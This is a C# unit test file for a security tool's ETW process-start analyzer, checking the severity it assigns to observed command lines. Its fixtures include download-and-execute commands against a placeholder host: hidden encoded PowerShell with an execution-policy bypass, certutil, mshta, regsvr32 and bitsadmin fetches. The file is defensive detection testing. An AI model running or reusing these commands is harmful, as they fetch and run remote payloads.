using Becetti.Security.Core.Services;

namespace Becetti.Security.Core.Tests;

public sealed class EtwMonitoringServiceTests
{
    [Theory]
    [InlineData("powershell.exe", "powershell.exe -NoProfile -Command Get-Process", "Information")]
    [InlineData("powershell.exe", "powershell.exe -NoProfile -EncodedCommand QUJDREVGR0hJSktM", "High")]
    [InlineData("powershell.exe", "powershell.exe -w hidden -EncodedCommand QUJD -ExecutionPolicy Bypass", "Critical")]
    [InlineData("certutil.exe", "certutil.exe -urlcache -split https://example.invalid/a.exe", "High")]
    [InlineData("mshta.exe", "mshta.exe https://example.invalid/payload", "High")]
    [InlineData("regsvr32.exe", "regsvr32.exe /s /n /u /i:http://example.invalid/a.sct scrobj.dll", "High")]
    [InlineData("bitsadmin.exe", "bitsadmin.exe /transfer job https://example.invalid/a.exe C:\\Temp\\a.exe", "High")]
    public void AnalyzeProcessStart_ClassifiesObservedCommandLine(string image, string commandLine, string expectedSeverity)
    {
        var item = EtwEventAnalyzer.AnalyzeProcessStart(image, 1234, 1, commandLine, DateTimeOffset.UnixEpoch);

        Assert.Equal(expectedSeverity, item.Severity);
        Assert.Equal("Process start", item.EventType);
        Assert.Equal(1234, item.ProcessId);
        Assert.Equal(DateTimeOffset.UnixEpoch, item.Timestamp);
        if (expectedSeverity == "Information")
            Assert.Null(item.Details);
        else
            Assert.NotNull(item.Details);
    }

    [Theory]
    [InlineData("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "powershell.exe")]
    [InlineData("/usr/bin/pwsh.exe", "pwsh.exe")]
    [InlineData("certutil.exe", "certutil.exe")]
    public void AnalyzeProcessStart_NormalizesImageToFileName(string image, string expectedName)
    {
        var item = EtwEventAnalyzer.AnalyzeProcessStart(image, 99, 4, "", DateTimeOffset.UtcNow);

        Assert.Equal(expectedName, item.ProcessName);
    }

    [Fact]
    public void AnalyzeProcessStart_TruncatesFlaggedCommandLines()
    {
        var command = "powershell.exe -EncodedCommand " + new string('A', 700);
        var item = EtwEventAnalyzer.AnalyzeProcessStart("powershell.exe", 5, 1, command, DateTimeOffset.UtcNow);

        Assert.Equal("High", item.Severity);
        Assert.NotNull(item.Details);
        Assert.True(item.Details!.Length <= 501);
    }
}
